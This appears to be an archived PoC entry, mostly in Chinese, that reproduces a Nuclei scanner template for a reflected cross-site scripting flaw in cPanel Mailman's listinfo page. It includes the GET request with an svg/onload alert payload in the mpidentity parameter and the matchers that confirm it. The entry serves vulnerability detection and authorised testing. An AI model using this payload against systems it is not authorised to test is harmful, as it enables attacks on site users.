---
title: 'cpanel-mailman-xss: cPanel Mailman - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: cpanel-mailman
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cpanel/cpanel-mailman-xss.yaml
biupoc_url: https://poc.biu.life/ti/WEBZ42eLGTtscjFwm7ltYLU0RvoN8rvdrrkl0xIKfPND-h_umvKKNBuYYl34x1hbKHoWGAy0dkSZZB8Rjin5gZ-xoaeiV6XUVI4
references: []
---

# cpanel-mailman-xss: cPanel Mailman - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WEBZ42eLGTtscjFwm7ltYLU0RvoN8rvdrrkl0xIKfPND-h_umvKKNBuYYl34x1hbKHoWGAy0dkSZZB8Rjin5gZ-xoaeiV6XUVI4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：cpanel-mailman
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

cPanel Mailman listinfo reflects the `mpidentity` query parameter into the HTML response without proper output encoding, resulting in reflected cross-site scripting.

## PoC

```yaml
id: cpanel-mailman-xss

info:
  name: cPanel Mailman - Cross-Site Scripting
  author: yshahinzadeh,amirmsafari
  severity: medium
  description: |
    cPanel Mailman listinfo reflects the `mpidentity` query parameter into the HTML response without proper output encoding, resulting in reflected cross-site scripting.
  reference:
    - https://blog.voorivex.team/two-cpanel-zero-day-vulnerabilities
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: xss,cpanel,mailman,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/mailman/listinfo?mpidentity=%3C/script%3E%3Csvg/onload=alert(document.domain)%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><svg/onload=alert(document.domain)>"
          - "mailman"
          - "gnu-head-tiny"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201b97b5106e622aeaf32c9478ae3a9939353fb900232d2eb60eb39833fc4b1edb022100f801d22737774d4d5f747b17f014ec1f5beb40bdf1360056fb6daacad657aca4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_cpanel-mailman-xss-cpanel-mailman-cross-site-scripting.yaml`](../../pocs/2026/2026_cpanel-mailman-xss-cpanel-mailman-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cpanel/cpanel-mailman-xss.yaml
- 无
